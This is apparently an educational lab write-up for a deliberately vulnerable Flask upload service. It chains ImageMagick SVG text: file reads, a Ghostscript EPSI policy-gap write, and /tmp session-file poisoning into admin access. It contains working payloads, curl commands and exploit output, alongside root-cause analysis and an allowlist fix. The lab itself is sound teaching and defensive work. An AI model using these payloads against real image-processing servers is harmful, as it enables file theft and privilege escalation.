# Lab 09: File Upload (ImageTragick2 — SVG File Read, Policy Bypass Write, `/tmp` Session Poisoning)

- **Vulnerability Category**: File Upload / ImageMagick coder-delegate confusion + incomplete policy allowlist + insecure server-side session storage
- **Difficulty**: Intermediate
- **Tech Stack**: Python 3.10 + Flask 2.0.1 + Gunicorn 20.1.0 + ImageMagick 6.9.11-60 (Q16) + Ghostscript 9.55.0 + Tesseract 4.1.1 (verifier OCR)
- **Roadmap Category**: 09 — File Upload
- **Docker Profile**: `upload-01` (root `docker-compose.yml`, no separate lab compose file)
- **Product / Workspace**: Frameflow / Frameflow Studio
- **Runtime Image**: stock Ubuntu 22.04 packages pinned to the Ubuntu archive snapshot `20261224T000000Z`; Ubuntu's default `policy.xml` is kept untouched in vulnerable mode

---

## 📖 Scenario Overview

**Frameflow** is a small creative-review workspace used by **Frameflow Studio**.
Members upload shoot originals and the server runs ImageMagick's `convert` to
produce a normalized PNG review preview.

You have valid credentials for a Frameflow member, **Maya Chen**:

```text
maya.chen@frameflow.test
gallery123
```

The studio director is **Elena Rossi**, Studio Director:

```text
elena.rossi@frameflow.test
```

Elena's account is managed separately and cannot sign in through the member
login form. The `/admin` control room checks the `role` value in the caller's
server-side session record and shows the director flag only to an
administrator session. Maya's normal session is stored at
`/tmp/frameflow_sessions/sess_<sid>` and her cookie is only an opaque
`frameflow_sid` value.

Frameflow accepts `.jpg`, `.jpeg`, `.png`, `.gif`, and `.webp` uploads (up to
8 MB) and stores the original under a predictable path:

```text
/tmp/frameflow_uploads/<member-handle>/<filename>
```

The upload handler checks only the filename extension, then runs:

```text
convert /tmp/frameflow_uploads/maya.chen/<file> \
  -auto-orient -strip -resize 1400x1400> \
  -background white -alpha remove -alpha off png:/tmp/frameflow_previews/<id>.png
```

The vulnerable container leaves the stock Ubuntu 22.04 `policy.xml` in place.
That policy blocks `PS`, `PS2`, `PS3`, `EPS`, `PDF`, and `XPS` by name, but it
is a **blocklist with gaps**: it does not deny the Ghostscript-backed `EPSI`,
`EPSF`, or `EPI` aliases, and it does not restrict `SVG`, `TEXT`, or `LABEL`
coders. Three exercises build on each other:

1. **Exercise 1 — Arbitrary file read**: upload an SVG document named `.jpg`
   that renders `/srv/frameflow/private/launch-token.txt` into the PNG preview
   through the `text:` coder.
2. **Exercise 2 — Arbitrary file write under `/tmp`**: upload a
   newline-prefixed PostScript file as `.jpg`, then upload a second `.jpg`
   containing an SVG wrapper that references the first through the
   policy-omitted `EPSI:` coder. The Ghostscript delegate runs the attacker's
   PostScript and writes an arbitrary file under `/tmp`. The proof is read back
   with Exercise 1.
3. **Exercise 3 — `/tmp` session poisoning**: use the Exercise 2 write to
   overwrite the logged-in session file
   `/tmp/frameflow_sessions/sess_<frameflow_sid>` with JSON whose `role` is
   `admin`. The browser cookie does not change; `/admin` now returns the
   director flag.

| Exercise | Target | Flag / Proof |
|---|---|---|
| 1 — Read | `/srv/frameflow/private/launch-token.txt` | `FLAG{1m4g3m4g1ck_svg_text_r34d}` |
| 2 — Write | `/tmp/<chosen-path>` through Ghostscript | Proof marker retrieved via Exercise 1 |
| 3 — Escalate | `/tmp/frameflow_sessions/sess_<sid>` → `/admin` | `FLAG{1m4g3m4g1ck_tmp_s3ss10n_pwn}` |

> **No external service is contacted.** Frameflow, the seeded private token,
> the upload paths, and the session files are all local to the single
> container. The session layout (`sess_<id>` in `/tmp` holding a trusted role)
> deliberately mirrors the classic PHP file-session design.

---

## 🧠 The Root Cause (Developer Mindset)

The vulnerable flow lives in `app/server.py`, `app/imaging.py`,
`app/uploads.py`, and `app/sessions.py`. The container runs stock Ubuntu
packages; the application itself has no image parser.

### 1. Extension checks and image errors do not constrain ImageMagick

`app/uploads.py` validates only the filename extension and stores the file
under `/tmp/frameflow_uploads/<handle>/`:

```python
safe_name = secure_filename(original_name)
extension = os.path.splitext(safe_name)[1].lower()
if extension not in ALLOWED_EXTENSIONS:   # .jpg .jpeg .png .gif .webp
    raise UploadValidationError(...)
```

The stored filename keeps its `.jpg` extension, but ImageMagick identifies a
file by content and by coder prefixes supplied inside the document. A file
named `.jpg` whose bytes are SVG is handled by the SVG/MSVG coder; a file that
fails to parse as JPEG simply fails that conversion. That failure does not
prevent the file from being stored for a later request.

`app/imaging.py` passes the stored path straight to the system `convert`
binary with no format allowlist, no `-define` hardening, and no MIME/magic
check:

```python
command = [
    "convert", input_path,
    "-auto-orient", "-strip",
    "-resize", PREVIEW_MAX_GEOMETRY,
    "-background", "white", "-alpha", "remove", "-alpha", "off",
    f"png:{preview_path}",
]
```

The whole lab follows from trusting ImageMagick's defaults on attacker-supplied
bytes.

### 2. Arbitrary read through the `text:` pseudo-coder

ImageMagick's internal SVG/MSVG renderer supports `<image xlink:href="...">`.
The `text:` coder reads a local path and renders its contents as text. With no
policy rule denying `SVG`/`MSVG`/`TEXT`/`LABEL`, this payload disguised as
`read.jpg` is enough:

```xml
<?xml version="1.0"?>
<svg xmlns="http://www.w3.org/2000/svg"
     xmlns:xlink="http://www.w3.org/1999/xlink" width="930" height="1200">
  <rect width="100%" height="100%" fill="white"/>
  <image xlink:href="text:/srv/frameflow/private/launch-token.txt"
         x="4" y="4" width="918" height="1188"/>
</svg>
```

The secret file is readable by the `frameflow` runtime user (`root:frameflow`,
mode `640`), so ImageMagick can open it. The app never displays the secret
directly; it only writes the rendered preview PNG to
`/tmp/frameflow_previews/<id>.png`. OCR recovers the rendered text.

### 3. Ubuntu's default policy is a blocklist that misses aliases

Ubuntu's stock `/etc/ImageMagick-6/policy.xml` includes:

```xml
<policy domain="path" rights="none" pattern="@*"/>
<policy domain="coder" rights="none" pattern="PS" />
<policy domain="coder" rights="none" pattern="PS2" />
<policy domain="coder" rights="none" pattern="PS3" />
<policy domain="coder" rights="none" pattern="EPS" />
<policy domain="coder" rights="none" pattern="PDF" />
<policy domain="coder" rights="none" pattern="XPS" />
```

The policy never denies delegates globally, and the coder blocklist names
`EPS` but not its Ghostscript-backed aliases `EPSI`, `EPSF`, or `EPI`.
ImageMagick resolves `EPSI` to the Encapsulated PostScript delegate, constructs
the Ghostscript command line, and runs `gs` as the `frameflow` user. The same
`convert` invocation also runs for a `.jpg` SVG wrapper because the wrapper
itself is valid SVG.

A PostScript payload is uploaded first as `.jpg` and stored untouched. It
starts with a newline so ImageMagick does not interpret it as PostScript during
the direct upload conversion; that direct conversion fails harmlessly with
`Not a JPEG file: starts with 0x0a 0x25`. The second upload is an SVG document
that points ImageMagick at the stored payload explicitly:

```xml
<image xlink:href="EPSI:/tmp/frameflow_uploads/maya.chen/write-payload.jpg"
       x="10" y="10" width="620" height="460"/>
```

Ghostscript 9.55.0 runs with `-dSAFER` by default, but `/tmp` inside the
container is writable by the `frameflow` user. The delegate is not a sandbox
for attacker-controlled PostScript: `(path) (w) file` writes wherever the
runtime user has permission. That yields an arbitrary write under `/tmp`:

```postscript
%!PS-Adobe-3.0 EPSF-3.0
%%BoundingBox: 0 0 600 800
/out (/tmp/frameflow-proof-abc123.txt) (w) file def
out (FRAMEFLOW PROOF ABC123) writestring
out closefile
/Helvetica findfont 18 scalefont setfont
40 400 moveto (Frameflow) show
showpage
```

### 4. Session files live in the same `/tmp` and trust their JSON `role`

`app/sessions.py` implements `FileSessionInterface`. The browser cookie
contains a 128-bit random `frameflow_sid`; the identity record is plain JSON in
a file:

```text
/tmp/frameflow_sessions/sess_<32-hex-sid>
```

```json
{"username":"maya.chen@frameflow.test","role":"member","name":"Maya Chen","login_at":"2026-12-25T07:02:05Z"}
```

Every request loads that file and `/admin` authorizes solely on
`session.get("role")`. The upload request does not modify the session, and
`save_session` deliberately skips rewriting untouched sessions, so the forged
file stays in place after Ghostscript overwrites it. The attacker already knows
the exact filename from their own cookie sid. Ghostscript runs as the same
`frameflow` user that owns the session file, so `(w) file` truncates and
replaces it with attacker-chosen JSON:

```json
{"username":"maya.chen@frameflow.test","role":"admin","name":"Maya Chen","login_at":"..."}
```

Now `GET /admin` with the original cookie is an administrator request and
returns `FLAG{1m4g3m4g1ck_tmp_s3ss10n_pwn}`.

Notice that file mode `0600` on the session file does not defend against
this: the ImageMagick/Ghostscript delegate and the web application run under
the same Unix account and share `/tmp`. This is the file-session analogue of
PHP's `session.save_path=/tmp` poisoning pattern.

### 5. Secure mode swaps the blocklist for an allowlist

`MODE=secure` keeps the **same pinned binaries and same app code** and replaces
`/etc/ImageMagick-6/policy.xml` with `app/policies/policy-secure.xml` before
Gunicorn starts:

```xml
<policy domain="delegate" rights="none" pattern="*" />
<policy domain="filter"   rights="none" pattern="*" />

<policy domain="coder"  rights="none" pattern="*" />
<policy domain="coder"  rights="read|write" pattern="{JPEG,PNG,GIF,WEBP}" />
<policy domain="module" rights="none" pattern="*" />
<policy domain="module" rights="read|write" pattern="{JPEG,PNG,GIF,WEBP}" />

<policy domain="path" rights="none" pattern="@*" />
```

Because ImageMagick evaluates policy rules in order, the blanket deny first
followed by the raster allowlist removes every delegate invocation (including
Ghostscript) and closes every coder family the lab abuses — `SVG`, `MSVG`,
`TEXT`, `LABEL`, `MSL`, `MVG`, `EPSI`, `EPSF`, `EPI`, `PS`, `PDF`, `XPS`,
`URL`, and the rest. Only the four raster formats the product accepts remain
readable/writable, and resource limits cap memory, disk, area, dimensions, and
time.

---

## ⚡ Exploitation Walkthrough (Hacker Mindset)

All commands below run from the repository root with `.env` present (copy
`.env.example` if needed). Start from a clean lab:

```bash
make up LAB=upload-01
```

### Step 1: Explore Frameflow

Open `http://127.0.0.1:8081` in a browser. The landing page introduces
Frameflow; `/login` shows Maya's demo credentials and has a **Use demo
credentials** button. For scripts, sign in with curl and save the cookie jar:

```bash
curl -i -c member.cookies \
  -X POST http://127.0.0.1:8081/api/login \
  -H 'Content-Type: application/json' \
  -d '{"email":"maya.chen@frameflow.test","password":"gallery123"}'
```

The response sets `frameflow_sid=<32 hex chars>`. Useful surface:

- `GET /studio` — upload form, latest result card, and your upload library.
- `POST /api/uploads` — multipart upload with field `image`; returns JSON with
  `id`, `stored_path`, `status`, `error`, and `preview_url`.
- `GET /api/uploads` — JSON list of Maya's uploads (includes `stored_path`).
- `GET /previews/<id>.png` — protected preview PNG for the owner (or an admin).
- `GET /admin` — returns **HTTP 403** for Maya's member session.
- `GET /healthz` — product, mode, ImageMagick/Ghostscript versions, active
  `policy_sha256`, upload root, and session directory.

```bash
curl -s -b member.cookies http://127.0.0.1:8081/healthz | python -m json.tool
curl -i -b member.cookies http://127.0.0.1:8081/admin
# HTTP/1.1 403 FORBIDDEN ... "Admin access required"
```

With `MODE=vulnerable`, `/healthz` reports:

```json
{
  "ok": true,
  "product": "Frameflow",
  "mode": "vulnerable",
  "imagemagick": "Version: ImageMagick 6.9.11-60 Q16 x86_64 ...",
  "ghostscript": "9.55.0",
  "policy_sha256": "4e3725373fd79c67026f656adff2032e66631c18f4ca6de4fffd4745f3f4b4b1",
  "upload_root": "/tmp/frameflow_uploads",
  "session_dir": "/tmp/frameflow_sessions"
}
```

A normal JPEG upload produces a ready PNG preview and shows the file in the
studio (the `normal-check.jpg` fixture in `exploit.py` does this
automatically). Uploading unsupported extensions such as `.php`, `.svg`, or
`.ps` directly is rejected by the extension check, which is why the payloads
below are named `.jpg`.

### Step 2: Exercise 1 — arbitrary file read with an SVG `.jpg`

Create `read.jpg`:

```bash
cat > read.jpg <<'EOF'
<?xml version="1.0"?>
<svg xmlns="http://www.w3.org/2000/svg"
     xmlns:xlink="http://www.w3.org/1999/xlink" width="930" height="1200">
  <rect width="100%" height="100%" fill="white"/>
  <image xlink:href="text:/srv/frameflow/private/launch-token.txt"
         x="4" y="4" width="918" height="1188"/>
</svg>
EOF
```

Upload it as `image/jpeg`:

```bash
curl -s -b member.cookies \
  -F 'image=@read.jpg;filename=read.jpg;type=image/jpeg' \
  http://127.0.0.1:8081/api/uploads | python -m json.tool
```

Expected result: `status: "ready"`, a preview URL such as
`/previews/<id>.png`, and the `stored_path`
`/tmp/frameflow_uploads/maya.chen/read.jpg`. Download the preview and inspect
it; the file contents are rendered into the PNG. The lab includes Tesseract in
the container for reliable OCR:

```bash
curl -s -b member.cookies \
  http://127.0.0.1:8081/previews/<id>.png -o read-preview.png

docker compose --env-file .env --profile upload-01 \
  exec -T upload01-app tesseract stdin stdout --psm 6 < read-preview.png
```

Output:

```text
FLAG{1m4g3m4g1ck_svg_text_r34d}
```

The preview is 930×1200 because ImageMagick's internal SVG renderer respects
the `<image>` dimensions and renders the text image onto the white backdrop.
Nothing in the Flask code ever opens `launch-token.txt`; the read happens
inside `convert` via the `text:` coder.

### Step 3: Exercise 2 — Ghostscript write under `/tmp` through `EPSI:`

The goal is to execute attacker-controlled PostScript through the policy gap.
First upload a PostScript payload named `write-payload.jpg`. The leading
newline keeps the direct upload conversion from recognizing it as PostScript;
it simply fails as a JPEG, which is fine because the file is stored:

```bash
printf '\n' > write-payload.jpg
cat >> write-payload.jpg <<'EOF'
%!PS-Adobe-3.0 EPSF-3.0
%%BoundingBox: 0 0 600 800
/out (/tmp/frameflow-proof-abc123.txt) (w) file def
out (FRAMEFLOW WRITE PROOF ABC123) writestring
out closefile
/Helvetica findfont 18 scalefont setfont
40 400 moveto (Frameflow) show
showpage
EOF

curl -s -b member.cookies \
  -F 'image=@write-payload.jpg;filename=write-payload.jpg;type=image/jpeg' \
  http://127.0.0.1:8081/api/uploads | python -m json.tool
```

The response shows `status: "failed"` and a harmless `Not a JPEG file: starts
with 0x0a 0x25` / `no pixels defined in cache` error, plus:

```text
stored_path: /tmp/frameflow_uploads/maya.chen/write-payload.jpg
```

Now create `write-wrapper.jpg`, a valid SVG document that forces the `EPSI`
coder against the stored payload path:

```bash
cat > write-wrapper.jpg <<'EOF'
<?xml version="1.0"?>
<svg xmlns="http://www.w3.org/2000/svg"
     xmlns:xlink="http://www.w3.org/1999/xlink" width="640" height="480">
  <rect width="100%" height="100%" fill="#f5f1e8"/>
  <image xlink:href="EPSI:/tmp/frameflow_uploads/maya.chen/write-payload.jpg"
         x="10" y="10" width="620" height="460"/>
</svg>
EOF

curl -s -b member.cookies \
  -F 'image=@write-wrapper.jpg;filename=write-wrapper.jpg;type=image/jpeg' \
  http://127.0.0.1:8081/api/uploads | python -m json.tool
```

This second upload returns `status: "ready"` and runs Ghostscript through the
`EPSI` delegate. The PostScript writes `/tmp/frameflow-proof-abc123.txt`.

Verify the write with Exercise 1 rather than reading the host filesystem:
upload `read-proof.jpg` whose SVG points `text:` at the proof file:

```bash
cat > read-proof.jpg <<'EOF'
<?xml version="1.0"?>
<svg xmlns="http://www.w3.org/2000/svg"
     xmlns:xlink="http://www.w3.org/1999/xlink" width="930" height="1200">
  <rect width="100%" height="100%" fill="white"/>
  <image xlink:href="text:/tmp/frameflow-proof-abc123.txt"
         x="4" y="4" width="918" height="1188"/>
</svg>
EOF

curl -s -b member.cookies \
  -F 'image=@read-proof.jpg;filename=read-proof.jpg;type=image/jpeg' \
  http://127.0.0.1:8081/api/uploads | python -m json.tool
```

Download its preview and OCR it the same way as Step 2; the marker
`FRAMEFLOW WRITE PROOF ABC123` is recovered. Why the two-stage payload? A
direct upload of an `.eps` or bare PostScript file is rejected by the extension
filter or blocked by the policy's `EPS` coder rule. The SVG wrapper is allowed
(the policy never blocks SVG), and the inner `EPSI:` reference selects the
unblocked alias of the Ghostscript delegate.

### Step 4: Exercise 3 — poison the `/tmp` session file and open `/admin`

Get the session id from the cookie jar and compute the session file path:

```bash
SID=$(awk '$6 == "frameflow_sid" {print $7}' member.cookies)
echo "session file: /tmp/frameflow_sessions/sess_${SID}"
```

Build a PostScript file that overwrites that exact path with admin JSON. The
JSON is safe inside a PostScript literal string (the only characters needing
escapes are `\`, `(`, and `)`; the JSON contains none of them apart from
quotes, which are ordinary characters inside PostScript strings):

```bash
SESSION_FILE="/tmp/frameflow_sessions/sess_${SID}"
FORGED='{"username":"maya.chen@frameflow.test","role":"admin","name":"Maya Chen","login_at":"2026-12-25T00:00:00Z"}'

{
  printf '\n%%!PS-Adobe-3.0 EPSF-3.0\n'
  printf '%%%%BoundingBox: 0 0 600 760\n'
  printf '/out (%s) (w) file def\n' "$SESSION_FILE"
  printf 'out (%s) writestring\n' "$FORGED"
  printf 'out closefile\n/Helvetica findfont 18 scalefont setfont\n40 400 moveto (Frameflow) show\nshowpage\n'
} > session-payload.jpg

cat > session-wrapper.jpg <<'EOF'
<?xml version="1.0"?>
<svg xmlns="http://www.w3.org/2000/svg"
     xmlns:xlink="http://www.w3.org/1999/xlink" width="640" height="480">
  <rect width="100%" height="100%" fill="#f5f1e8"/>
  <image xlink:href="EPSI:/tmp/frameflow_uploads/maya.chen/session-payload.jpg"
         x="10" y="10" width="620" height="460"/>
</svg>
EOF

curl -s -b member.cookies \
  -F 'image=@session-payload.jpg;filename=session-payload.jpg;type=image/jpeg' \
  http://127.0.0.1:8081/api/uploads | python -m json.tool
curl -s -b member.cookies \
  -F 'image=@session-wrapper.jpg;filename=session-wrapper.jpg;type=image/jpeg' \
  http://127.0.0.1:8081/api/uploads | python -m json.tool
```

The cookie did not change. Request `/admin` with the same cookie:

```bash
curl -s -b member.cookies http://127.0.0.1:8081/admin | grep -o 'FLAG{[^}]*}'
```

Output:

```text
FLAG{1m4g3m4g1ck_tmp_s3ss10n_pwn}
```

The `/admin` page's session snapshot now shows `"role": "admin"`, while the
cookie still holds Maya's original member session id. In the browser, after
running the two uploads (or the exploit script), navigate to
`http://127.0.0.1:8081/admin` with the same browser session and copy the studio
flag.

> If you have already poisoned your session, use a fresh login or
> `make reset LAB=upload-01` to return to the member view.

### Step 5: Run the automated exploit

```bash
python labs/09-file-upload/upload-01-imagetragick2/exploit.py \
  --url http://127.0.0.1:8081 \
  --expected-mode vulnerable
```

The script performs:

1. `GET /healthz` — checks product `Frameflow`, mode, versions, policy hash,
   and session directory.
2. Signs in as Maya and verifies `/admin` returns **403** with no flag.
3. Uploads a valid JPEG fixture and verifies a `ready` PNG preview, proving the
   normal path works.
4. **Read**: uploads the 930×1200 SVG `text:$PRIVATE_TOKEN_PATH` payload as
   `.jpg`, downloads its preview, and runs Tesseract OCR inside the container
   via `docker compose exec -T upload01-app tesseract stdin stdout --psm 6`.
5. **Write**: uploads a newline-prefixed PostScript payload that writes a
   random `/tmp/frameflow-proof-<token>.txt`, uploads an `EPSI:` SVG wrapper,
   then uploads a `text:` read-back payload and OCRs the proof marker.
6. **Escalate**: uses the submitted session id to target
   `/tmp/frameflow_sessions/sess_<sid>`, overwrites it with admin JSON through
   the same EPSI chain, confirms the cookie is unchanged, and requires `/admin`
   to return HTTP 200 with the director flag.

Expected vulnerable output (verified):

```text
[*] Frameflow workspace='Frameflow Studio' mode='vulnerable' imagemagick=6.9.11-60 ghostscript=9.55.0
[+] Signed in as Maya Chen (maya.chen@frameflow.test); file-backed session id 27ebc9c8... received.
[+] Member session receives HTTP 403 on /admin (studio flag hidden).
[+] Sanity check: normal JPEG upload works and returned a PNG preview (519 bytes).
[*] Exercise 1 - upload an SVG disguised as .jpg that renders text:/srv/frameflow/private/launch-token.txt into the preview.
[+] Rendered /srv/frameflow/private/launch-token.txt through the text: coder into preview /previews/82991845b6efe2d7.png.
[+] Container-side Tesseract OCR recovered: FLAG{1m4g3m4g1ck_svg_text_r34d}
[!] Exercise 1 reproduced: arbitrary file read leaked FLAG{1m4g3m4g1ck_svg_text_r34d}
[*] Exercise 2 - chain an SVG .jpg wrapper to the Ghostscript delegate through the policy-omitted EPSI coder and write a proof file under /tmp.
[*] Stored newline-prefixed PostScript as frameflow-write-payload-hmlwqv.jpg at /tmp/frameflow_uploads/maya.chen/frameflow-write-payload-hmlwqv.jpg (direct conversion status='failed').
[+] Ghostscript executed the PostScript payload via EPSI: and created /tmp/frameflow-proof-hmlwqv.txt (wrapper preview status='ready').
[+] The written proof was retrieved through the Exercise 1 text: file read.
[!] Exercise 2 reproduced: arbitrary write under /tmp verified with marker 'FRAMEFLOW WRITE PROOF HMLWQV'.
[*] Exercise 3 - use the /tmp write to overwrite this login's server-side session file with role=admin JSON.
[*] Session file target is /tmp/frameflow_sessions/sess_<sid>; PostScript payload stored at /tmp/frameflow_uploads/maya.chen/frameflow-session-payload-jwkuyj.jpg.
[+] Overwrote /tmp/frameflow_sessions/sess_<sid> with role=admin JSON while keeping the same cookie (27ebc9c8...).
[!] Exercise 3 reproduced: poisoned session opened /admin and returned FLAG{1m4g3m4g1ck_tmp_s3ss10n_pwn}
[+] Test PASSED in vulnerable mode (all exercises reproduced).
```

Session ids, upload ids, tokens, and durations vary per run.

Tuning options:

| Flag | Default | Purpose |
|---|---|---|
| `--url` | `http://127.0.0.1:8081` | Lab base URL |
| `--expected-mode` | none | Assert `vulnerable` or `secure` from `/healthz` |
| `--exercise` | `all` | Run `read`, `write`, `escalate`, or `all` |
| `--basic-auth` | none | Optional Basic Auth credentials as `user:password` |
| `--timeout` | `30` | Per-request HTTP timeout (seconds) |

Individual exercises:

```bash
python labs/09-file-upload/upload-01-imagetragick2/exploit.py --exercise read
python labs/09-file-upload/upload-01-imagetragick2/exploit.py --exercise write
python labs/09-file-upload/upload-01-imagetragick2/exploit.py --exercise escalate
```

Note that `--exercise escalate` still needs a valid member login; the script
creates its own session and poisons that session. `--exercise write` uses
Exercise 1's read primitive internally to verify the written proof, and
`make test LAB=upload-01` runs the default `--exercise all`.

### Step 6: Verify secure mode blocks all three exercises

Edit `.env` to `MODE=secure`, reset the lab so the entrypoint selects the
allowlist policy and clears the ephemeral `/tmp`, then run the verifier:

```bash
# Edit .env: MODE=secure
make reset LAB=upload-01
python labs/09-file-upload/upload-01-imagetragick2/exploit.py \
  --url http://127.0.0.1:8081 \
  --expected-mode secure
```

Expected secure output (verified):

```text
[*] Frameflow workspace='Frameflow Studio' mode='secure' imagemagick=6.9.11-60 ghostscript=9.55.0
[+] Signed in as Maya Chen (maya.chen@frameflow.test); file-backed session id dd9e95f3... received.
[+] Member session receives HTTP 403 on /admin (studio flag hidden).
[+] Sanity check: normal JPEG upload works and returned a PNG preview (519 bytes).
[*] Exercise 1 - upload an SVG disguised as .jpg that renders text:/srv/frameflow/private/launch-token.txt into the preview.
[+] Exercise 1 blocked: upload status=failed and ImageMagick refused the SVG coder ("convert-im6.q16: attempt to perform an operation not allowed by the security policy `SVG' @ error/delegate.c/InvokeDe...").
[*] Exercise 2 - chain an SVG .jpg wrapper to the Ghostscript delegate through the policy-omitted EPSI coder and write a proof file under /tmp.
[*] Stored newline-prefixed PostScript as frameflow-write-payload-wlhnyq.jpg at /tmp/frameflow_uploads/maya.chen/frameflow-write-payload-wlhnyq.jpg (direct conversion status='failed').
[+] Exercise 2 blocked: SVG wrapper was refused by the allowlist policy ("convert-im6.q16: attempt to perform an operation not allowed by the security policy `SVG' @ error/delegate.c/InvokeDe..."); no proof file was written or read back.
[*] Exercise 3 - use the /tmp write to overwrite this login's server-side session file with role=admin JSON.
[*] Session file target is /tmp/frameflow_sessions/sess_<sid>; PostScript payload stored at /tmp/frameflow_uploads/maya.chen/frameflow-session-payload-kpxsme.jpg.
[+] Exercise 3 blocked: Ghostscript never ran ("convert-im6.q16: attempt to perform an operation not allowed by the security policy `SVG' @ error/delegate...."); /admin still returns HTTP 403 for the member.
[+] Test PASSED in secure mode (all exercises blocked; normal JPEG upload still works).
```

The normal JPEG upload succeeds in both modes, and each exploit payload is
rejected with `attempt to perform an operation not allowed by the security
policy` from ImageMagick. `/admin` still returns 403 for the member session.

Restore vulnerable mode for further practice:

```bash
# Edit .env: MODE=vulnerable
make reset LAB=upload-01
```

---

## 📚 Real-World Background

The lab name nods to **ImageTragick** (CVE-2016-3714) and the long tail of
ImageMagick coder/delegate policy gaps that followed. The original ImageTragick
research showed that ImageMagick's delegate commands — the external programs it
runs for formats such as MVG, SVG, and PostScript — could be influenced through
attacker-controlled image content. ImageMagick responded by shipping a
`policy.xml` that disables risky coders and URL delegates by default, and
distributions such as Ubuntu adopted similar policies.

Policy blocklists are fragile by construction:

- **Aliases multiply the attack surface.** Blocking `EPS` does not block
  `EPSI`, `EPSF`, or `EPI`; each is a separate coder name that resolves to the
  same Ghostscript delegate. New coders or aliases added in later releases are
  missed until someone updates the list.
- **Pseudo-coders compose.** `SVG` is a rich document format. Its `<image>`
  element accepts `xlink:href` values such as `text:`, `label:`, `msl:`, or
  `https:`. Unless every referenced coder and delegate is blocked, a single
  allowed top-level format can reach the others.
- **Delegates are not sandboxes.** Ghostscript's `-dSAFER` raises the bar for
  PostScript, but the delegate still runs with the web application's Unix
  identity and whatever filesystem paths that account can access. A writable
  `/tmp` is shared with session files and uploads.
- **File sessions in `/tmp` are shared state.** PHP's `session.save_path=/tmp`
  is the classic example: an arbitrary-write primitive in `/tmp` can target
  `sess_<id>`, and applications that trust the serialized session data without
  integrity protection are one write away from privilege escalation.

The remediation has two independent halves:

1. **Constrain the image processor with an allowlist** (and keep ImageMagick
   and Ghostscript patched). At the time of writing, the maintained
   ImageMagick branches with fixes for later coder/delegate policy bypasses
   are **6.9.13-61** and **7.1.2-36** or newer. Upgrading alone is not a
   substitute for denying all unneeded coders, modules, and delegates.
2. **Do not store trusted session state in a shared temp directory.** Keep
   session data in a database or a dedicated directory outside the image
   processor's writable world, and treat session data as server-side state
   that must not be modifiable by processing workers.

In production, run image conversion in a locked-down worker or separate
container with a read-only root filesystem, a private scratch directory, no
shared writable tmp with web sessions, and seccomp/AppArmor/SELinux or gVisor
isolation.

---

## 🪵 Full-Visibility Logging

This lab reuses `shared/python/lab_logging.py` and emits one JSON object per
line on stdout only. The entrypoint redirects Gunicorn access logs to
`/dev/null` and keeps Gunicorn's own error log on stderr, so `docker compose
logs upload01-app` is dominated by structured JSON from the `lab` logger.
Request logging intentionally records raw request bodies, credentials, session
cookies, uploaded metadata, and response bodies with no redaction.

Key events:

- **HTTP** — `http.request` and `http.response` include request id, method,
  path, remote address, headers (including `Cookie: frameflow_sid=...`), raw
  body/form/JSON fields, file field names, current Flask session, status,
  duration, response headers, response body, and session snapshot.
- **Auth** — `auth.login_success`, `auth.login_failed`, `auth.logout`.
- **Uploads** — `upload.accepted` (filename, stored path, size, extension),
  `upload.processed` (status, returncode, duration, preview path, error),
  `upload.rejected`, `upload.failed`.
- **Imaging** — `imaging.convert_start` and `imaging.convert_finish` record
  the full `convert` argv, return code, `stdout`, `stderr`, timeout flag,
  duration, and policy error summary.
- **Previews and admin** — `preview.served`, `preview.denied`,
  `admin.access_denied`, and `admin.access_granted` (the latter includes the
  full session dict, making the poisoned `role: "admin"` visible).

Representative sequence from a vulnerable run (fields trimmed for readability):

```json
{"event":"http.request","method":"POST","path":"/api/login","headers":{"Content-Type":"application/json",...},"json":{"email":"maya.chen@frameflow.test","password":"gallery123"},"session":{}}
{"event":"auth.login_success","user":"maya.chen@frameflow.test","role":"member"}
{"event":"http.response","path":"/api/login","status":200,"session":{"username":"maya.chen@frameflow.test","role":"member","name":"Maya Chen","login_at":"..."}}
{"event":"upload.accepted","upload_id":"...","user":"maya.chen@frameflow.test","filename":"read.jpg","stored_path":"/tmp/frameflow_uploads/maya.chen/read.jpg","size":262,"extension":".jpg"}
{"event":"imaging.convert_start","input_path":"/tmp/frameflow_uploads/maya.chen/read.jpg","command":["convert","/tmp/frameflow_uploads/maya.chen/read.jpg","-auto-orient","-strip","-resize","1400x1400>","-background","white","-alpha","remove","-alpha","off","png:/tmp/frameflow_previews/<id>.png"]}
{"event":"imaging.convert_finish","returncode":0,"timed_out":false,"duration_ms":311.66,"status":"ready","preview_exists":true,"stderr":"","error":""}
{"event":"upload.processed","upload_id":"...","status":"ready","returncode":0,"preview_path":"/tmp/frameflow_previews/<id>.png"}
{"event":"admin.access_granted","user":"maya.chen@frameflow.test","role":"admin","session":{"username":"maya.chen@frameflow.test","role":"admin","name":"Maya Chen","login_at":"..."}}
```

For a failed direct PostScript upload, `imaging.convert_finish` shows the
policy-safe failure:

```json
{"event":"imaging.convert_finish","returncode":1,"status":"failed","stderr":"convert-im6.q16: Not a JPEG file: starts with 0x0a 0x25 `/tmp/frameflow_uploads/maya.chen/write-payload.jpg' @ error/jpeg.c/JPEGErrorHandler/338.\n...","error":"convert-im6.q16: no pixels defined in cache ... | convert-im6.q16: Not a JPEG file: starts with 0x0a 0x25 ..."}
```

In secure mode the same upload surfaces the allowlist denial:

```json
{"event":"imaging.convert_finish","returncode":1,"status":"failed","stderr":"convert-im6.q16: attempt to perform an operation not allowed by the security policy `SVG' @ error/delegate.c/InvokeDelegate/...","error":"convert-im6.q16: attempt to perform an operation not allowed by the security policy `SVG' ..."}
```

Useful inspection commands:

```bash
# Follow the JSON log stream
make logs LAB=upload-01

# Show only upload/imaging events
docker compose --env-file .env --profile upload-01 logs upload01-app \
  | grep -E 'upload\.processed|imaging\.convert_finish'

# Confirm the allowlist blocked every exploit in secure mode
docker compose --env-file .env --profile upload-01 logs upload01-app \
  | grep 'security policy'

# Inspect the active policy inside the container
docker compose --env-file .env --profile upload-01 exec -T upload01-app \
  cat /etc/ImageMagick-6/policy.xml
```

Environment controls:

| Variable | Default | Effect |
|---|---|---|
| `MODE` | `vulnerable` | `vulnerable` uses stock Ubuntu policy; `secure` uses the allowlist policy |
| `SECRET_KEY` | lab default | Flask secret key (file-backed sessions use random ids, not signed cookies) |
| `LOG_LEVEL` | `INFO` | Python log level for the JSON logger |
| `LOG_BODY_LIMIT` | `65536` | Maximum response body bytes recorded per request |
| `UPLOAD01_TMPFS_SIZE` | `128m` | Size of the `/tmp` tmpfs mounted in `upload01-app` |
| `SERVICE_NAME` | `upload01-app` | Service name included in JSON logs |

The container mounts `/tmp` as
`tmpfs:size=128m,mode=1777,noexec,nosuid,nodev`; uploads, previews, session
